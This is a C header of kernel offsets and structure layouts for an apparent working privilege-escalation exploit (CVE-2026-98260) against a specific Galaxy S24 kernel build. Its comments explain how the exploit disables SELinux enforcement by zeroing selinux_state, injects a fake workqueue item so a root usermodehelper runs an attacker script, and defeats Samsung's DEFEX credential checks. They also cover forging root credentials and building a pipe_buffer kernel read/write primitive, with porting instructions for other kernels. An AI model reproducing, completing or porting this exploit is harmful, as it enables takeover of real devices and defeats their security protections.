/*
 * offsets_ezk5.h -- kernel offsets and per-device constants for the
 * CVE-2026-98260 payload on Galaxy S24 (EZK5 / One UI 9 / Android 17).
 * Everything in this file is specific to ONE kernel build; the payload
 * logic in timer-dzj3-apk.c is generic.
 *
 * Device: Galaxy S24 (SM-S9210 / e1q), Snapdragon 8 Gen 3
 * Kernel: 6.1.162-android14-11-3610365-abS9210ZCU6EZK5 (EZK5)
 * Profile: EZK5 (paired with libtimer_*_ezk5.so via RootTargets.kt)
 *
 * Derived from S9210ZCU6EZK5 boot.img (Image sha256 5fffdbba...):
 *   - symbols recovered with vmlinux-to-elf (~108k symbols)
 *   - struct layouts and sizes verified with the embedded .BTF
 *   - call sites verified by disassembling do_timer_create / prepare_creds /
 *     dup_task_struct with llvm-objdump
 *
 * Static status: calibrated from the boot.img only; NOT yet device-tested.
 *
 * Derived from the device's vmlinux (symtab + disasm).  To port to another
 * kernel, re-derive each group:
 *   - *_STATIC   unslid (link-time) symbol addresses from the symbol table
 *   - *_SITE     kmem_cache_alloc return addresses (matched in the kmem
 *                trace against site_static + slide; the slide is learned
 *                from the first captured timer site)
 *   - *_LOW21    the low 21 bits of a site (kept for diagnostics; runtime
 *                matching uses the exact site + slide instead)
 *   - *_OFF      struct field offsets (BTF / disasm verified)
 *   - *_ALLOC / *_BYTES / *_REQ  kmem_cache object sizes
 */
#ifndef OFFSETS_EZK5_H
#define OFFSETS_EZK5_H

/* Page-size assumption: the linear-map pfn math and the order-1 reclaim
 * channel both hard-code 4 KB pages.  The EZK5 Image is a 4K-page build. */
#define PAGE 4096UL

/* do_timer_create+0xa8, return address of the
 * kmem_cache_alloc(posix_timers_cache, GFP_KERNEL|__GFP_ZERO) call at
 * 0xffffffc008193958. */
#define STATIC_TIMER_SITE 0xffffffc00819395cULL
#define TIMER_SITE_LOW21 0x19395cULL
/* posix_timers_cache object: sizeof(struct k_itimer) = 264 on this build
 * (BTF verified).  The cache has no SLAB_HWCACHE_ALIGN, so bytes_req ==
 * bytes_alloc. */
#define TIMER_ALLOC 0x108ULL

/* cred_jar: sizeof(struct cred) (176, BTF verified) and the HWCACHE_ALIGN
 * bytes_alloc (192). */
#define CRED_REQ 0xb0ULL
#define CRED_ALLOC 0xc0ULL

/* Link-time addresses (symtab) and BTF field offsets. */
#define SELINUX_STATE_STATIC 0xffffffc00a542618ULL
#define PANIC_ON_WARN_STATIC 0xffffffc00a25ac08ULL

/*
 * The rb_erase zero-plant aimed at selinux_state: writing 8 zero bytes at
 * SELINUX_STATE_STATIC itself would clear "initialized" (+2) with it, and
 * the kernel then treats every SID as "before initial load_policy".
 * Instead aim the 8-byte zero at selinux_state-7: the window covers the
 * tail bytes of the idle avc_latest_notif_update.notif_lock at -8 (4-byte
 * qspinlock + padding -- zeroing is a no-op while uncontended), plus
 * padding, plus enforcing itself.  initialized stays 1.
 * BTF layout on EZK5: enforcing(0), checkreqprot(1), initialized(2),
 * policycap[](3..10), android_netlink_*(11..12) -- identical to DZK2.
 */
#define SELINUX_ENFORCE_ZAP (SELINUX_STATE_STATIC - 7ULL)

/*
 * workqueue UMH injection: A fake work_struct whose func is
 * call_usermodehelper_exec_work is linked into the idle system_unbound_wq
 * pool worklist; the kernel then spawns our helper as a legitimate root
 * usermodehelper, which sidesteps Samsung DEFEX entirely (no cred forgery
 * for it to catch).  Offsets verified against EZK5 vmlinux + BTF:
 *   wq->dfl_pwq 0xb0 (BTF workqueue_struct.dfl_pwq)
 *   pwq->pool 0x00, pwq->wq 0x08, pwq->work_color 0x10 (dword+16),
 *   pwq->nr_in_flight 0x1c+4*color, pwq->nr_active 0x5c, max_active 0x60
 *   pool->worklist 0x28, pool->nr_idle 0x3c (nr_workers 0x38)
 *   work->data 0x00 (pwq|color<<4|5), work->entry 0x08, work->func 0x18
 */
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc00a25ac60ULL
#define UMH_EXEC_WORK_STATIC 0xffffffc0080d3bfcULL
#define WQ_DFL_PWQ_OFF 0xb0
#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x5c
#define PWQ_MAX_ACTIVE_OFF 0x60
#define POOL_WORKLIST_OFF 0x28
#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18
/*
 * subprocess_info / completion layouts (BTF verified on EZK5: work at 0,
 * complete 0x30, path 0x38, argv 0x40, envp 0x48, wait 0x50, retval 0x54,
 * init 0x58, cleanup 0x60, data 0x68; sizeof = 112).
 * call_usermodehelper_exec_work reads wait at +0x50 and complete at +0x30,
 * matching this layout.
 */
struct umh_completion
{
    unsigned done;
    unsigned pad0;
    unsigned lock;
    unsigned pad1;
    unsigned long long next;
    unsigned long long prev;
};
struct umh_kernel_data
{
    struct umh_completion completion; /* 32 */
    char path[256];                  /* the helper binary to exec */
    char arg[16];                    /* "--umh" */
    char uid[16];                    /* decimal client uid */
    unsigned long long argv[4];
    unsigned long long envp[1];
};
struct umh_subprocess_info
{
    unsigned char work[48]; /* work_struct: data/entry/func */
    unsigned long long complete;
    unsigned long long path;
    unsigned long long argv;
    unsigned long long envp;
    int wait;
    int retval;
    unsigned long long init;
    unsigned long long cleanup;
    unsigned long long data;
};
#define ROOT_UMH_WORK_OFF 0x400  /* fake work_struct inside the reclaimed page */
#define ROOT_UMH_DATA_OFF 0x800  /* umh_kernel_data inside the reclaimed page */
#define ROOT_UMH_PWQ_OFF 0xa00   /* fake pool_workqueue inside the page */
/*
 * The UMH helper runs /system/bin/sh on a script: the usermodehelper exec
 * must target a system-signed binary (a directly exec'ed helper from
 * /data/local/tmp can be killed by KDP/DEFEX before its first
 * instruction), while the script does the /system/bin/logcat bind-mount
 * KDP trick and the ksud late-load itself.
 */
#define ROOT_UMH_PATH "/system/bin/sh"
#define ROOT_UMH_ARG "/data/local/tmp/samtimer/umh_action.sh"

/*
 * DEFEX credential-violation bypass: get_task_creds() looks the task up in
 * creds_fast_hash (0xffffffc00a5c6d08, .data; verified in EZK5 disasm:
 * get_task_creds does adrp 0xffffffc00a5c6000; add #0xd08 + pid*8 under
 * creds_hash_update_lock).  A NULL bucket entry makes get_task_creds return
 * stored uid 0, which matches the forged uid 0.  creds_hash is an 8-byte
 * pointer array indexed directly by pid when pid <= 0x8000.
 */
#define CREDS_FAST_HASH_STATIC 0xffffffc00a5c6d08ULL

/* cred field offsets (BTF verified: uid 0x4, securebits 0x24, security 0x78). */
#define CRED_UID_OFF 0x4ULL
/* securebits: clearing it drops Android's SECURE_NOROOT, so an euid=0
 * exec grants the bounding-set capabilities again. */
#define CRED_SECUREBITS_OFF 0x24ULL
/* Only capability/selinux/integrity are built in and only SELinux wants a
 * cred blob, so lsm_set_blob_sizes() leaves its offset at 0. */
#define SELINUX_BLOB_OFF 0x0ULL
#define SELINUX_SID_KERNEL 1U
/* Full bounding set (CAP_LAST_CAP+1 bits). */
#define FULLCAP 0x1ffffffffffULL

/* Link-time symbols for the fake cred's refcounted sub-objects. */
#define ROOT_USER_STATIC 0xffffffc00a280ac0ULL
#define INIT_USER_NS_STATIC 0xffffffc00a280830ULL
#define INIT_UCOUNTS_STATIC 0xffffffc00a282298ULL
#define INIT_GROUPS_STATIC 0xffffffc00a281de0ULL

/* task_struct::cred and dup_task_struct()'s task_struct_cachep call site.
 * BTF: cred at 0x838, sizeof(task_struct) = 4800 = 0x12c0. */
#define OFF_TASK_CRED 0x838ULL
#define TASK_ALLOC_LOW21 0xac27cULL
#define TASK_ALLOC_BYTES 0x12c0ULL
/* Unslid call sites (from EZK5 vmlinux disasm): prepare_creds'
 * kmem_cache_alloc return address (bl at 0xffffffc0080e5320) and
 * dup_task_struct's kmem_cache_alloc_node return address (bl at
 * 0xffffffc0080ac278).  Sites are matched as site_static + slide. */
#define CRED_SITE_STATIC 0xffffffc0080e5324ULL
#define TASK_SITE_STATIC 0xffffffc0080ac27cULL

/*
 * posix-cpu-timer queue leftmosts inside task_struct (BTF: posix_cputimers
 * at 0x790, bases[] at 0, 0x18, 0x30, each tqhead.rb_leftmost at base+0x10 ->
 * 0x7A0 / 0x7B8 / 0x7D0).  The walk reads the leftmost first and skips a
 * queue whose leftmost is NULL.  Zeroing these three makes a reap of a
 * failed-plant zombie safe; the roots are never dereferenced.
 */
#define OFF_TQ_LEFTMOST_0 0x7A0ULL
#define OFF_TQ_LEFTMOST_1 0x7B8ULL
#define OFF_TQ_LEFTMOST_2 0x7D0ULL

/*
 * task_struct::loginuid (sessionid at +0x8FC).  BTF verified: loginuid at
 * 0x8F8.  The zombie-repair probe writes here and reads it back through
 * /proc/<pid>/loginuid, which is world-readable -- unlike panic_on_warn,
 * which is root-only on Samsung builds.
 */
#define OFF_TASK_LOGINUID 0x8F8ULL

/*
 * pipe_buffer kernel read/write primitive:
 * one timer plant repoints pipe->bufs (pipe_inode_info+0xa8) at a fake
 * pipe_buffer whose ->page is the vmemmap struct page of the target RAM
 * page.  read() then copies kernel memory to userspace, and a CAN_MERGE
 * write() merges into it.  EZK5 BTF verified:
 *   pipe_inode_info.bufs at 0xa8 (sizeof 184 = 0xb8)
 *   pipe_buffer: page 0, offset 8, len 0xc, ops 0x10, flags 0x18
 *   sizeof(struct page) = 64
 *   vmemmap_populate compares against 0xfffffffe00000000 with VA_BITS=39
 */
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc00922ad50ULL
#define VMEMMAP_BASE 0xfffffffe00000000ULL
#define MEMSTART_ADDR 0x80000000ULL
#define STRUCT_PAGE_SIZE 0x40ULL
#define PIPE_INFO_BUF_OFF 0xa8ULL
#define PIPE_BUF_FAKE_OFF 0x28ULL

/*
 * Kernel-image physical layout: symbols in the kernel image (.data like
 * system_unbound_wq) are read through their linear-map alias, which needs
 * the physical load address of the (unslid) image; the KASLR slide is
 * added at use.  If a device differs, the umh dry run finds the right one
 * from KERNEL_PHYS_CANDIDATES by read-only validation before anything is
 * written.
 */
#define KERNEL_VA_BASE 0xffffffc008000000ULL
#define KERNEL_PHYS_LOAD 0xa8000000ULL
/* Unslid kernel phys-base candidates for the dry-run validation loop. */
#define KERNEL_PHYS_CANDIDATES \
    0xa8000000ULL, 0x80000000ULL, 0xa0000000ULL, 0x88000000ULL, \
    0x90000000ULL, 0xb0000000ULL

/*
 * worker_pool idle accounting, for the UMH injection's "pool must be
 * idle" check (BTF verified: worklist 0x28, nr_workers 0x38, nr_idle 0x3c).
 */
#define POOL_NR_WORKERS_OFF 0x38
#define POOL_NR_IDLE_OFF 0x3c

#endif /* OFFSETS_EZK5_H */
